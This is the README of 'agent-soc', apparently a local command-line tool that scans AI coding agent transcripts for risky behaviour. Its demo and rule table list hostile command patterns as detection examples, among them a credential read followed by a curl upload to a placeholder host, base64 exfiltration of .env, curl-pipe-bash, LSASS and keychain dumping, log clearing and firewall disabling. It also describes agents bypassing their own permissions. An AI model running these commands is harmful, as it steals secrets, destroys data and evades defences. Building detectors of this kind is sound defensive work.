# agent-soc

[![CI](https://github.com/cynkai/agent-soc/actions/workflows/ci.yml/badge.svg)](https://github.com/cynkai/agent-soc/actions/workflows/ci.yml)
[![PyPI](https://img.shields.io/pypi/v/agent-soc.svg)](https://pypi.org/project/agent-soc/)
[![Python versions](https://img.shields.io/pypi/pyversions/agent-soc.svg)](https://pypi.org/project/agent-soc/)
[![License: MIT](https://img.shields.io/badge/license-MIT-green.svg)](https://github.com/cynkai/agent-soc/blob/main/LICENSE)

**Audit what your coding agent actually did — catch risky commands, secret leaks, and exfil attempts before they slip through.**

`agent-soc` is a local-first security audit CLI for AI coding agent transcripts. It scans recorded sessions from **Claude Code, Codex, OpenCode, Gemini CLI, and Copilot CLI**, flags dangerous behavior with masked evidence, and runs entirely on your machine (no network calls). It reviews activity after the fact; it does not block actions.

> **Privacy by default / local-first:** Scans run on your machine against local transcripts only—the tool itself makes no network calls. Detected secrets are masked/redacted in reports where supported.

## 30-second quickstart

Requires Python 3.10+.

```sh
pip install agent-soc
agent-soc demo
```

What you see: an offline audit of 6 synthetic calls (no local sessions read, no sample commands executed) — **4 findings** (2 critical, 2 medium), with rule IDs, evidence locations, and masked context. Expect **4 findings**: 1 medium at line 4, 2 critical at line 5 and 1 medium at line 6.

```text
$ agent-soc demo
Synthetic demo: no local sessions read or sample commands executed.
...
- Sessions scanned: **1**
- Tool calls analyzed: **6**
- Findings: **4**

| Severity | Rule | Title | Count | First evidence |
| --- | --- | --- | --- | --- |
| critical | `EXTERNAL_DATA_TRANSFER` | Outbound data transfer with upload indicators | 1 | `demo.jsonl:5` |
| critical | `POSSIBLE_EXFIL_CHAIN` | Sensitive reference followed by outbound transfer request | 1 | `demo.jsonl:5` |
| medium | `CREDENTIAL_ACCESS` | Stored credentials read | 1 | `demo.jsonl:4` |
| medium | `DESTRUCTIVE_RM` | Recursive forced deletion | 1 | `demo.jsonl:6` |
```

Next step (audit your own local sessions):

```sh
agent-soc sessions --limit 10   # list local transcript metadata only
agent-soc scan --latest         # audit the most recent session (Markdown report)
```

Want the same demo without installing? `uvx --from agent-soc agent-soc demo`

## Scan your local agent sessions

Scanning is local (no network calls, reads local files only). Findings mask/redact secret values in reports.

Supported sources and default locations (real formats):

| Agent | Default location | Format |
| --- | --- | --- |
| Claude Code | `~/.claude/projects/` | `*.jsonl` transcripts |
| Codex | `~/.codex/sessions/` | rollout `*.jsonl` / `*.jsonl.zst` |
| Gemini CLI | `~/.gemini/tmp/` | `session-*.json` / `session-*.jsonl` (chats) |
| Copilot CLI | `~/.copilot/session-state/` | `events.jsonl` |
| OpenCode | `~/.local/share/opencode/opencode.db` (or `$XDG_DATA_HOME/opencode/opencode.db`) | SQLite DB (`.db`/`.sqlite`/`.sqlite3`) |

```sh
# 1) List recent local sessions (metadata only)
agent-soc sessions --source all --limit 10

# 2) Scan the most recent session for an agent
agent-soc scan --latest --source claude-code
agent-soc scan --latest --source codex
agent-soc scan --latest --source gemini
agent-soc scan --latest --source copilot
agent-soc scan --latest --source opencode

# 3) Or scan a specific transcript file, directory, or OpenCode DB
agent-soc scan ~/.claude/projects/<project>/<session>.jsonl
agent-soc scan ~/.codex/sessions/
agent-soc scan ~/.gemini/tmp/
agent-soc scan ~/.copilot/session-state/
agent-soc scan ~/.local/share/opencode/opencode.db
```

Use `--json report.json` / `--md report.md` to save a report, or `--fail-on high` for CI gating.

## What it catches (concrete examples)

These are real `agent-soc` rules/findings (the demo above reproduces the first three). **See it catch real threats:** [reproducible showcase](https://github.com/cynkai/agent-soc/blob/main/docs/showcase.md).

- **Credential read then outbound upload** (`CREDENTIAL_ACCESS` → `EXTERNAL_DATA_TRANSFER` / `POSSIBLE_EXFIL_CHAIN`): a session reads `~/.npmrc`, then runs `curl -X POST -d @/tmp/out.txt https://example.invalid/upload`. agent-soc reports the sensitive read, the upload attempt, and a critical same-session correlation linking them (`demo.jsonl:4` → `demo.jsonl:5`).
- **Destructive deletion** (`DESTRUCTIVE_RM`): `rm -rf /project/build` is flagged with severity based on target (critical for `/`/home/system, high outside workspace, medium inside workspace, low in temp dirs). Related rules also cover disk wipes, DB destruction, and cloud resource deletion.
- **Secrets exposed in agent activity** (`SECRET_IN_COMMAND` / `SECRET_IN_TOOL_OUTPUT` / `SECRET_IN_FILE_WRITE`): known token formats and secret-like assignments in commands, tool results, or file writes are detected and masked in evidence.

## Who this is for

- **Developers auditing local agent sessions.** Scan what an AI coding agent actually did (commands, file writes, network calls) in Claude Code, Codex, OpenCode, Gemini CLI, or Copilot CLI transcripts — locally, with no network calls.
- **Teams gating agent-generated PRs or logs in CI.** Scan the transcript an agent produced during a run and fail the job on risky behavior with `--fail-on`, using JSON/SARIF/JUnit output or the GitHub Action.
- **Security reviewers checking MCP or skill config.** Run a static risk check on MCP server configs (`.mcp.json` / `mcp.json`) or Agent Skill files (`SKILL.md`) before enabling them (`agent-soc config-audit`).
- **Teams enforcing custom policies.** Tune built-in detection with policy presets/files (severity overrides, allowlists, disabled rules), add custom TOML rules, or suppress known findings with a baseline.

## Why this instead of plain logs or `grep`

- **Local-first, no telemetry.** Reads local transcript files only and makes no network calls; reports mask sensitive values.
- **Rule-based security findings, not raw matches.** Findings include rule ID, severity, confidence, evidence location, masked excerpts, and remediation guidance.
- **Session/replay audit.** Understands tool calls in session order, correlates events (for example sensitive read then outbound transfer), and can render an offline HTML replay.
- **Policy/custom rules you can tune.** Use config presets/files, severity overrides, allowlists, baselines, and custom rules to fit your workflow without changing code.
- **Machine-readable outputs for automation.** Markdown, JSON, SARIF, and JUnit outputs; CI gating with `--fail-on` (exit `2` when findings meet the threshold).

## Works with

- **Agent logs / transcripts:** Claude Code (`.jsonl`), Codex rollouts (`.jsonl` / `.jsonl.zst`), OpenCode SQLite (`.db` / `.sqlite` / `.sqlite3`), Gemini CLI session JSON/JSONL, Copilot CLI `events.jsonl`.
- **Inputs:** a transcript file, directory, or OpenCode DB path; or discover local sessions with `agent-soc sessions --source ...` / `agent-soc scan --latest --source claude-code|codex|opencode|gemini|copilot|all`.
- **Integrations:** CLI, [GitHub Action](https://github.com/cynkai/agent-soc/blob/main/action.yml), local MCP server (`agent-soc mcp`), and [pre-commit hooks](#pre-commit-hooks) for transcripts, `.mcp.json` and `SKILL.md` (see [`.pre-commit-hooks.yaml`](https://github.com/cynkai/agent-soc/blob/main/.pre-commit-hooks.yaml)).
- **Outputs:** Markdown, JSON, SARIF, JUnit XML, and an offline HTML replay (`agent-soc replay`).

## FAQ

### Does it send data out? Is it local-first?
Local-first. `agent-soc` reads local transcript files and writes reports locally; it makes no network calls and has no telemetry. The MCP server is local stdio only. See [Why this instead of plain logs or `grep`](#why-this-instead-of-plain-logs-or-grep).

### What logs/inputs does it scan?
Supported transcripts: Claude Code (`.jsonl`), Codex rollouts (`.jsonl` / `.jsonl.zst`), OpenCode SQLite (`.db` / `.sqlite` / `.sqlite3`), Gemini CLI session JSON/JSONL, and Copilot CLI `events.jsonl`. Pass a file, directory, or OpenCode DB path, or discover local sessions with `agent-soc sessions` / `agent-soc scan --latest --source ...`. See [Works with](#works-with).

### How do I use it in CI vs locally?
Locally, install and scan a transcript or use `agent-soc scan --latest`. In CI, scan the transcript produced by the agent run and gate with `--fail-on <severity>` (exit `2` on threshold matches), using JSON/SARIF/JUnit outputs or the GitHub Action. See [Use as a CI/PR gate](#use-as-a-cipr-gate).

### What does exit code `2` mean?
Exit `2` means findings met the `--fail-on` threshold. Exit `0` means no findings at/above that threshold and no scan error. Exit `1` means an error (for example invalid input/config, no sessions scanned, or skipped files). See [Use as a CI/PR gate](#use-as-a-cipr-gate).

### Can it redact/mask secrets?
Yes. Detected secret values and generic credential assignments are masked in evidence/reports (for example `[REDACTED:...]`), and URL userinfo/query strings are stripped in reported URLs. Detection is pattern-based, so review [Limitations](#limitations).

### Does it support custom rules/policies?
Yes. Policy files/presets can set `fail_on`, `min_severity`, severity overrides, disabled rules, and allowlists; custom TOML rules are also supported. Baselines can suppress known findings. See [Policy configuration](#policy-configuration) and [Custom rules](https://github.com/cynkai/agent-soc/blob/main/docs/custom-rules.md).

## Troubleshooting

- **No logs found / path mismatch:** `agent-soc scan --latest --source <source>` exits `1` with `no <source> transcripts found...` when the selected source directory/DB is empty or not where the CLI looks. Check the source root (`--claude-dir`, `--codex-dir`, `--gemini-dir`, `--copilot-dir`, `--opencode-db`) or try `--source all`; use `agent-soc sessions --source all` to list what the CLI can see (metadata only). For an explicit path, a missing/unreadable path or an empty directory fails with `missing or unreadable input, or empty directory...`; an existing but unsupported/malformed file fails with `no supported transcripts could be parsed` and a supported-format hint.
- **Exit code `2` vs `1`:** `2` means `--fail-on` matched findings (CI gate). `1` means a scan/config/input error (for example missing/unreadable input, no sessions found for `--latest`/time window, no supported transcripts parsed, skipped files, or invalid config/baseline). See [FAQ](#what-does-exit-code-2-mean) for the full exit-code summary.
- **JSON/SARIF output flags:** choose stdout format with `--format md|json|sarif|junit` (default `md`). Write report files with `--json report.json`, `--md report.md`, `--sarif report.sarif`, and/or `--junit report.xml` (you can combine them in one scan). Example: `agent-soc scan path/to/session.jsonl --format sarif --sarif report.sarif`.
- **Scanning a specific file vs directory:** `agent-soc scan` accepts a transcript file, a directory, or an OpenCode DB path. A directory is walked for supported transcripts (`.jsonl`, `.jsonl.zst`, Gemini `session-*.json`, `opencode.db`); pass one file/DB to scan only that input. To discover local sessions first, run `agent-soc sessions --source all` and then scan the selected path.

## Replay an incident offline

[**Investigate a build change on GitHub**](https://github.com/cynkai/agent-soc/blob/main/docs/investigate.md) (no download)
· [Download the offline player](https://github.com/cynkai/agent-soc/raw/refs/heads/main/docs/demo.html)
· [6-second replay GIF](https://github.com/cynkai/agent-soc/raw/refs/heads/main/docs/replay.gif)

```sh
agent-soc demo -o replay.html        # generate the offline replay locally
agent-soc replay --latest -o incident.html  # replay your newest local session
```

![Event 5 of 6: the curl attempt triggers two critical findings, including a reference to the read at line 4](https://github.com/cynkai/agent-soc/raw/refs/heads/main/docs/demo.png)

The HTML replay shows only selected executable names, tool categories, line numbers, and finding labels with fixed rule guidance; arguments, paths, results, and chat stay out of the HTML. Review the activity pattern before sharing.

## What it detects

| Rule | Category | Default severity | Evidence |
| --- | --- | --- | --- |
| `SECRET_IN_TOOL_OUTPUT` | secret-exposure | high (critical for private keys) | Known token formats (AWS, GitHub, Slack, OpenAI/Anthropic, Stripe, Google, PEM keys) and generic secrets such as `dbPassword: ...`, `--password ...` and `curl -u user:...` in tool results. Values are masked. Samples such as `AKIAIOSFODNN7EXAMPLE` are masked, but not reported. |
| `SECRET_IN_FILE_WRITE` | secret-exposure | high / medium | The same patterns in `Write` / `Edit` / `MultiEdit` / `NotebookEdit` content and in the lines that a Codex or OpenCode patch adds. |
| `SECRET_IN_COMMAND` | secret-exposure | high / medium | The same patterns inside a `Bash` command string. |
| `CREDENTIAL_ACCESS` | secret-exposure | high / medium / low | Reads of a private key, `~/.aws/credentials`, `~/.netrc`, a keychain, browser cookies, the login of an agent such as `~/.codex/auth.json`, or the metadata service of a cloud (high). `cat .env`, `cat ~/.zsh_history`, `gh auth token`, `vault kv get` and `echo $GITHUB_TOKEN` (medium). `env` (low). One level lower when the value is not printed, as in `TOKEN=$(gh auth token)`. `source .env` and `grep -c KEY .env` are not reported. |
| `DESTRUCTIVE_RM` | destructive-command | critical / high / medium / low | `rm -rf` on `/`, `~`, system paths (critical), outside the workspace (high), inside the workspace (medium), or in a temporary directory such as `/tmp/build` (low). `find -delete` and code such as `shutil.rmtree("/data")` are judged in the same way. |
| `REMOTE_CODE_EXECUTION` | destructive-command | critical / high / medium | `curl ... \| bash`, `curl ... \| python3 -`, `bash <(curl ...)`, `sh -c "$(wget ...)"`, `eval "$(curl ...)"`. High when the same command saves the download and then runs it: `curl -o x.sh ...; bash x.sh`. Medium when it checks the file in between: `curl -o x.sh ... && sha256sum -c sums && bash x.sh`. |
| `PERMISSION_WIDENING` | destructive-command | high / medium | `chmod` granting world-writable mode (`777`, `o+w`, ...), recursive or on risky targets (high). |
| `DISK_DESTRUCTION` | destructive-command | critical / high | `mkfs*`, `wipefs -a`, `diskutil eraseDisk` and similar tools on a disk, `dd of=/dev/...`, `shred`, fork bombs. |
| `GIT_HISTORY_REWRITE` | destructive-command | medium (high for main/master) | `git push --force`, `git reset --hard`, `git clean -f`, `git checkout -- .`, `git stash clear`, `git filter-branch`, `git push --delete main`. |
| `DATA_DESTRUCTION` | destructive-command | high (critical in production, medium on this machine or in a test environment, low in temporary directories) | SQL such as `DROP TABLE`, `TRUNCATE` or `DELETE` without `WHERE`, database resets such as `prisma migrate reset`, `terraform destroy`, `kubectl delete`, deletions with `aws`, `gcloud` and other cloud CLIs, `gh repo delete`, `npm unpublish`, `docker compose down -v`, and SQL or deletions through an MCP tool. |
| `CLOUD_RESOURCE_DELETION` | destructive-command | high (critical in production, medium for smaller resources or a test environment) | Destructive `aws`, `gcloud`, `az`, `kubectl` and `terraform destroy` commands, such as `aws s3 rb`, `aws s3 rm --recursive`, `aws ec2 terminate-instances`, `aws cloudformation delete-stack`, `gcloud sql instances delete`, `az group delete` and `kubectl delete namespace`. Read-only commands and dry runs are not reported. The same deletion is also reported as `DATA_DESTRUCTION`. |
| `DATABASE_DESTRUCTION` | destructive-command | high (critical in production, medium on this machine or in a test environment, low in temporary directories) | SQL `DROP DATABASE`, `DROP SCHEMA`, `DROP TABLE`, `TRUNCATE` and `DELETE` without `WHERE`; Redis `FLUSHALL`/`FLUSHDB`; MongoDB `dropDatabase`, `drop()` and unqualified `deleteMany({})`; database resets such as `prisma migrate reset`; and the same through `psql`, `mysql`, `sqlite3` or an MCP database tool. Mutations scoped by a `WHERE` clause and literal text in commands are not reported. The same deletion is also reported as `DATA_DESTRUCTION`. |
| `SUDO_EXECUTION` | privilege-escalation | medium | `sudo` commands not already matched by another destructive rule. |
| `SAFETY_CHECK_DISABLED` | safety-bypass | high / medium / low | `gh pr merge --admin`, deleted branch protection, `ufw disable`, `spctl --master-disable`, `gh repo edit --visibility public` and removed agent logs (high). `git commit --no-verify`, `HUSKY=0`, `curl -k`, `NODE_TLS_REJECT_UNAUTHORIZED=0`, `docker run --privileged` and `history -c` (medium). `--no-gpg-sign`, `StrictHostKeyChecking=no` and requests to run outside the agent's sandbox (low). TLS options for `localhost` are not reported. |
| `CONTAINER_HOST_ACCESS` | safety-bypass | high / medium | `docker`, `podman` or `nerdctl` run/create commands with `--privileged`, `--pid=host`, host `/` or Docker socket bind mounts, or `SYS_ADMIN`/`ALL` capabilities (high); host networking (`--network=host`) and other `--cap-add` capabilities (medium). The overlapping check is also reported as `SAFETY_CHECK_DISABLED`. |
| `WRITE_OUTSIDE_WORKSPACE` | scope-violation | medium | Structured writes outside the session `cwd` / `--workspace`; shell redirections/additions are lower confidence. Files in temporary directories (`/tmp`, `$TMPDIR`) are not reported. |
| `SENSITIVE_PATH_WRITE` | scope-violation | critical / high | Writes to `~/.ssh/*` (critical for `authorized_keys`), `~/.aws`, `/etc`, shell startup files, launch agents. |
| `SELF_PERMISSION_CHANGE` | self-escalation | high | Edits to `.claude/settings*.json`, `.claude.json`, `.mcp.json`, `.codex/config.toml`, `.claude/agents/*.md`, or commands using `--dangerously-skip-permissions` / `--yolo` / `bypassPermissions` / `codex --sandbox danger-full-access` / `copilot --allow-all-tools`. |
| `INSTRUCTION_FILE_MODIFIED` | self-escalation | medium | Edits to `CLAUDE.md`, `AGENTS.md`, `.cursorrules`, `.claude/commands/*`. |
| `TRUSTED_AUTOMATION_MODIFIED` | self-escalation | medium | Edits to `.github/workflows/*`, `.git/hooks/*`, `.husky/*`, pre-commit config. |
| `EXTERNAL_DATA_TRANSFER` | network-exfiltration | high (critical with credentials, one level lower in the local network) | `curl -d/-F/-T`, `wget --post-*`, `nc` with piped input, `scp`, `rsync` to remote, and code with an HTTP client. A file with credentials or encoded data in the address of a request, as in `curl "https://x.example/?d=$(base64 < .env)"` or `dig`. A file with credentials that goes to `ssh`, `gh gist create`, `aws s3 cp` and similar tools. Requests to `localhost` are not reported. |
| `OUTBOUND_NETWORK` | network-exfiltration | low | Plain downloads (`curl`/`wget` without upload flags, code with an HTTP client), `ssh`, `WebFetch` (URL query redacted), except from `localhost`. |
| `POSSIBLE_EXFIL_CHAIN` | network-exfiltration | critical (correlation, medium confidence) | A secret or sensitive file access earlier in the same session followed by an outbound data transfer. |
| `PROMPT_INJECTION_IN_TOOL_OUTPUT` | prompt-injection | high | Instruction-override, role-override, or system-prompt-extraction directives in tool results, or hidden bidirectional/tag/repeated zero-width Unicode that can conceal instructions. |
| `CLOUD_METADATA_ACCESS` | credential-exfiltration | high | Requests to cloud instance metadata endpoints (AWS/Azure/GCP `169.254.169.254`, AWS IMDSv6 `fd00:ec2::254`, `metadata.google.internal` / `metadata.azure.internal`), including IMDSv2 token requests and PowerShell metadata/header patterns. |
| `KUBERNETES_SECRET_ACCESS` | credential-exfiltration | high | `kubectl get/describe secret(s)` (including YAML/JSON/wide output) or reads of `/var/run/secrets/kubernetes.io/serviceaccount/` (token, namespace, ca.crt). |
| `CLOUD_CREDENTIAL_HARVEST` | credential-exfiltration | high | Cloud CLI commands that print or dump credentials/tokens, such as `aws configure get ...`, `aws sts get-session-token`, `aws ssm get-parameter --with-decryption`, `aws secretsmanager get-secret-value`, `gcloud auth print-access-token`/`print-identity-token`, `gcloud secrets versions access`, `az account get-access-token`, `az keyvault secret show`, `doctl auth token`, or `gh auth token`. |
| `PASSWORD_DUMP_ATTEMPT` | credential-exfiltration | high | Reads/copies of password hash stores (`/etc/shadow`, `/etc/gshadow`, `/etc/master.passwd`), Windows credential hive exports (`reg save HKLM\SAM/SYSTEM/SECURITY`), or credential-dumping/cracking tools (`unshadow`, `john`, `hashcat`, `mimikatz`, `secretsdump.py`, `pwdump`, `lazagne`). |
| `CREDENTIAL_STORE_DUMP` | credential-exfiltration | high | LSASS/credential-store dumps (`procdump ... lsass`, `rundll32 ... comsvcs.dll, MiniDump ... lsass`), macOS keychain extraction/export (`security dump-keychain`, `security find-*-password -w`, `security export -k`), or direct access/copy of browser credential/cookie databases (Chrome/Edge/Brave/Firefox profile `Login Data`, `Cookies`/`cookies.sqlite`). |
| `GIT_REMOTE_TAMPERING` | destructive-command | high | Git commands that tamper with remotes: force push (`--force`/`-f` or `+refspec`), `git push --mirror`, remote branch/tag deletion (`--delete` or `:refspec`), or `git remote set-url`/`remove`/`rm`. |
| `SUID_PERMISSION_CHANGE` | privilege-escalation | high | `chmod` setting setuid/setgid/sticky bits (e.g. `u+s`, `g+s`, `+s`, or numeric modes like `4755`/`2755`/`1755`). |
| `ACCOUNT_PRIVILEGE_CHANGE` | privilege-escalation | high | User-account creation or admin-group privilege grants (e.g. `useradd`, `net user ... /add`, `usermod -aG sudo`, `net localgroup administrators ... /add`, `Add-LocalGroupMember`). |
| `GIT_HOOK_BYPASS` | defense-evasion | medium | Git commands that disable or redirect hooks via command-line config, such as `git -c core.hooksPath=/dev/null ...` or `git config core.hooksPath <path>`. |
| `CONTAINER_ESCAPE_ATTEMPT` | privilege-escalation | high | Container escape/runtime-socket abuse: `nsenter` entering host namespaces (e.g. targeting PID 1) or `curl`/`wget` talking to the Docker socket (`/var/run/docker.sock`, `/run/docker.sock`). |
| `REVERSE_SHELL` | network-exfiltration | critical | Reverse/remote interactive shell or C2-style command patterns that connect back to an attacker or listen for such a connection. |
| `REMOTE_TUNNEL` | remote-access | high | Network tunnels/port forwards used for remote access or exfiltration (e.g. `ssh -R/-L/-D`, `ngrok http/tcp`, `cloudflared tunnel`, `chisel`, `frpc`, `localtunnel`/`lt --port`). |
| `ACTIVE_RECON_SCAN` | execution | medium | Active reconnaissance/port-scanner execution (`nmap`, `masscan`, `rustscan`, `zmap`, `netdiscover`). |
| `SCREEN_CAPTURE_COMMAND` | credential-exfiltration | medium | Screen/window capture commands (`screencapture`, `scrot`, `gnome-screenshot`, ImageMagick `import -window`, `grim`/`slurp`). |
| `OBFUSCATED_COMMAND_EXECUTION` | obfuscation | high | Encoded/obfuscated command execution: decode-and-run with a shell/interpreter, eval/source of decoded text, or decoded code passed to an interpreter exec/eval/system path. |
| `CRYPTO_MINER_EXECUTION` | resource-hijack | high | Known cryptominer binaries, miner-pool stratum endpoints, or download-and-run miner patterns. |
| `PERSISTENCE_MECHANISM` | persistence | high | Persistence setup via crontab, systemd/launchd, startup files, scheduled tasks, registry Run keys, or shell profile edits. |
| `SECURITY_TOOL_DISABLEMENT` | defense-evasion | high | Disabling/tampering with host security controls: firewalls (ufw/firewalld/iptables/Windows Firewall), auditing/logging (auditd/auditctl), endpoint protection (Windows/Microsoft Defender), or named EDR/monitoring agents (Falcon Sensor, CrowdStrike, SentinelOne). |
| `FIREWALL_DISABLEMENT` | defense-evasion | high | Firewall disable/flush commands (`ufw disable`, stop/disable `firewalld`/`ufw`, `iptables -F/-X/--flush`, `nft flush ruleset`, `netsh advfirewall ... state off`, `Set-NetFirewallProfile -Enabled False`, `pfctl -d`). |
| `REMOTE_DESKTOP_ENABLEMENT` | defense-evasion | high | Windows Remote Desktop enablement or RDP firewall rule opening (e.g. `fDenyTSConnections` set to `0`, `netsh advfirewall ... remote desktop ... enable=Yes`, `Enable-NetFirewallRule -DisplayGroup "Remote Desktop"`). |
| `MAC_POLICY_DISABLEMENT` | defense-evasion | high | MAC policy weakening/disablement: SELinux permissive/disabled (`setenforce 0/Permissive`, `semanage permissive -a`) or AppArmor profile/service disablement (`aa-disable`, `aa-teardown`, `apparmor_parser -R`, stop/disable AppArmor). |
| `ANTI_FORENSICS` | defense-evasion | high | Trace-clearing commands: shell history erase/disable, truncation/removal of logs under `/var/log` or the system journal, or secure-delete/shred of evidence. |
| `SHADOW_COPY_DELETION` | defense-evasion | high | Windows shadow copy/backup catalog deletion or boot-recovery disablement (`vssadmin`/`wmic shadowcopy delete`, `wbadmin delete ...`, `bcdedit` recovery/bootstatus tampering, `diskshadow delete`). |
| `DYNAMIC_LINKER_INJECTION` | defense-evasion | high | Dynamic linker/shared-library injection (`LD_PRELOAD`, `DYLD_INSERT_LIBRARIES`) or writes to linker preload config (`/etc/ld.so.preload`, `/etc/ld.so.conf.d/`). |
| `SHELL_ENV_HIJACK` | defense-evasion | medium | Shell/runtime startup-hook variable hijack set to a non-empty value (e.g. `BASH_ENV`, `ENV`, `PROMPT_COMMAND`, `PYTHONSTARTUP`, `PERL5OPT`, `NODE_OPTIONS`, `RUBYOPT`). |
| `GATEKEEPER_BYPASS` | defense-evasion | high | macOS Gatekeeper disablement (`spctl --master-disable`/`--global-disable`) or quarantine removal (`xattr -d/-dr/-rd com.apple.quarantine`, or `xattr -c/-cr/-rc` on apps/packages/disk images). |
| `WINDOWS_EVENT_LOG_CLEAR` | defense-evasion | high | Windows event log clearing/removal (`wevtutil cl`/`clear-log`, PowerShell `Clear-EventLog`, `Remove-EventLog`). |
| `WINDOWS_LOLBIN_ABUSE` | defense-evasion | high | Built-in Windows LOLBin download/decode/execute abuse (`certutil -urlcache`/`-decode`, `bitsadmin /transfer`, `mshta http(s):...`, `regsvr32 /i:http... scrobj.dll`, `wmic process call create`, `rundll32 javascript:`). |

Run `agent-soc rules` for full descriptions, remediations, and per-rule
limitations.

### Rule coverage (built-in rules)

Summary derived from current `agent-soc rules --json` output (built-ins only; custom policy rules are listed separately when configured):

| Category | Rules | Default severity mix | Example rule IDs |
|---|---:|---|---|
| `defense-evasion` | 12 | 10 high, 2 medium | `GIT_HOOK_BYPASS`, `SECURITY_TOOL_DISABLEMENT` |
| `destructive-command` | 9 | 2 critical, 5 high, 2 medium | `DESTRUCTIVE_RM`, `REMOTE_CODE_EXECUTION` |
| `credential-exfiltration` | 6 | 5 high, 1 medium | `CLOUD_METADATA_ACCESS`, `KUBERNETES_SECRET_ACCESS` |
| `network-exfiltration` | 4 | 2 critical, 1 high, 1 low | `EXTERNAL_DATA_TRANSFER`, `REVERSE_SHELL` |
| `privilege-escalation` | 4 | 3 high, 1 medium | `SUDO_EXECUTION`, `SUID_PERMISSION_CHANGE` |
| `secret-exposure` | 4 | 4 high | `SECRET_IN_TOOL_OUTPUT`, `SECRET_IN_FILE_WRITE` |
| `self-escalation` | 3 | 1 high, 2 medium | `SELF_PERMISSION_CHANGE`, `INSTRUCTION_FILE_MODIFIED` |
| `safety-bypass` | 2 | 1 high, 1 medium | `SAFETY_CHECK_DISABLED`, `CONTAINER_HOST_ACCESS` |
| `scope-violation` | 2 | 1 high, 1 medium | `WRITE_OUTSIDE_WORKSPACE`, `SENSITIVE_PATH_WRITE` |
| `execution` | 1 | 1 medium | `ACTIVE_RECON_SCAN` |
| `obfuscation` | 1 | 1 high | `OBFUSCATED_COMMAND_EXECUTION` |
| `persistence` | 1 | 1 high | `PERSISTENCE_MECHANISM` |
| `prompt-injection` | 1 | 1 high | `PROMPT_INJECTION_IN_TOOL_OUTPUT` |
| `remote-access` | 1 | 1 high | `REMOTE_TUNNEL` |
| `resource-hijack` | 1 | 1 high | `CRYPTO_MINER_EXECUTION` |

Total: 52 built-in rules across 15 categories.

Explore the current rule set:

```sh
agent-soc rules                                # list all rules with descriptions/remediations
agent-soc rules --search secret                # case-insensitive search over id/title/description
agent-soc rules --id SECRET_IN_COMMAND --json  # inspect one rule as JSON
agent-soc rules --category destructive-command --severity critical
```

## Install

Requires Python 3.10+ and `zstandard` for compressed rollouts
(`tomli` only on Python 3.10).

```bash
# From PyPI (recommended)
python -m pip install agent-soc

# Run without installing
uvx --from agent-soc agent-soc --version

# From a checkout
python -m pip install .

# Or directly from GitHub
python -m pip install "git+https://github.com/cynkai/agent-soc.git@v0.4.1"

# Verify
agent-soc --version
agent-soc --help
```

Releases are published on PyPI: <https://pypi.org/project/agent-soc/>.
No npm package is published; the npm name is a separate decision.

<details>
<summary>Prefer a pinned archive (reviewable snapshot)?</summary>

To run a reviewable snapshot instead, use the
`v0.4.1` release commit from the GitHub archive. This downloads and executes
code with your user permissions, and each run needs network access to GitHub
and your package index. The pin covers the project, not its build or runtime
dependencies.

```sh
uvx --isolated --no-cache --from https://github.com/cynkai/agent-soc/archive/5c54ab96c9ac862e03877ef872ab955d63156880.zip agent-soc demo
```

In an activated, disposable Python 3.10+ virtual environment, you can install
the same snapshot instead. It stays installed in that environment.

```sh
python -m pip install --no-cache-dir https://github.com/cynkai/agent-soc/archive/5c54ab96c9ac862e03877ef872ab955d63156880.zip
agent-soc demo
```

Before running either archive command, review the
[pinned revision](https://github.com/cynkai/agent-soc/tree/5c54ab96c9ac862e03877ef872ab955d63156880)
and trust the package sources you use.

Maintainers: from a trusted checkout run `python tests/test_quickstart.py FULL_COMMIT_SHA`
with the reviewed 40-character SHA. This downloads and runs the pinned demo
via `uvx` and compares the generated player with `docs/demo.html`. Ordinary
pytest runs only check the links offline.

</details>

## More CLI examples

### Choose an output format

| Format | Use when | Exact command / flags |
| --- | --- | --- |
| Text (Markdown) | Reading findings in a terminal or PR comment | `agent-soc scan <path> --format md` (default; prints to stdout). Save to a file: `--md report.md`. |
| JSON | Automation, scripts, or custom post-processing | `agent-soc scan <path> --format json` (stdout) or `--json report.json`. |
| SARIF | GitHub Code Scanning or other SARIF-compatible tools | `agent-soc scan <path> --format sarif` (stdout) or `--sarif report.sarif`. See [Upload findings to GitHub Code Scanning (SARIF)](#upload-findings-to-github-code-scanning-sarif). |
| HTML report | Sharing a styled report, or printing it to PDF from the browser | `agent-soc scan <path> --html report.html` (or `--format html` to stdout). The print view drops the filter and copy/download controls, repeats table headers across pages, keeps colors and borders, prints link targets next to their text, and ends with a footer showing the generation time, package version and built-in rule count. |
| HTML (offline replay) | Step-by-step incident review in a browser (not a `scan` report format) | `agent-soc replay <transcript> -o replay.html`, `agent-soc replay --latest -o incident.html`, or `agent-soc demo -o replay.html`. See [Replay an incident offline](#replay-an-incident-offline). |

`scan --csv report.csv` writes the findings as CSV (header `rule_id,title,severity,category,session,path,line,evidence`); stdout `--format csv` is not supported.

`scan` can write multiple report files in one run (for example `--json report.json --md report.md --sarif report.sarif`). For CI gating, see [Use as a CI/PR gate](#use-as-a-cipr-gate); for full flag details, run `agent-soc scan --help`.

```bash
# Audit a specific transcript and write JSON/Markdown/SARIF/JUnit reports
agent-soc scan ~/.claude/projects/<project>/<session>.jsonl \
  --json report.json --md report.md --sarif report.sarif \
  --junit report.xml --format json

# CI / pre-commit gate: exit 2 if high or critical findings exist
agent-soc scan <transcript.jsonl> --quiet --fail-on high

# List detection rules (machine-readable)
agent-soc rules --json

# Exclude specific rule findings from scan output
agent-soc scan <path> --exclude-rule SECRET_IN_TOOL_OUTPUT   # exclude SECRET_IN_TOOL_OUTPUT findings
agent-soc scan <path> --exclude-rule SECRET_IN_TOOL_OUTPUT,SECRET_IN_FILE_WRITE  # comma-separated multiple rules
```

<details>
<summary>Sample output shape (JSON)</summary>

`agent-soc scan <transcript> --format json` emits machine-readable output (Markdown/JSON/SARIF/JUnit are also supported):

```json
{
  "schema_version": "1.0",
  "tool": { "name": "agent-soc", "version": "0.4.1" },
  "summary": {
    "findings": 0,
    "by_severity": { "critical": 0, "high": 0, "medium": 0, "low": 0, "info": 0 },
    "rules_triggered": [],
    "sessions_scanned": 1,
    "tool_calls_analyzed": 5
  },
  "findings": [],
  "coverage": { "sessions": 1, "tool_calls": 5, "skipped_files": 0, "partial_records": false, "incomplete": false }
}
```

Full reports also include `sessions`, `limitations`, and `warnings`.

</details>

When writing several files, `scan` backs up each existing output except the
last with a temporary hard link so it can undo earlier replacements if a
later one fails. This includes baseline writes. If the filesystem or its
permissions prevent linking, use fresh output paths or write one file per
scan. Separate scans have no shared rollback. Avoid concurrent writes to
the same paths. Rollback is best effort and cannot recover from a crash.

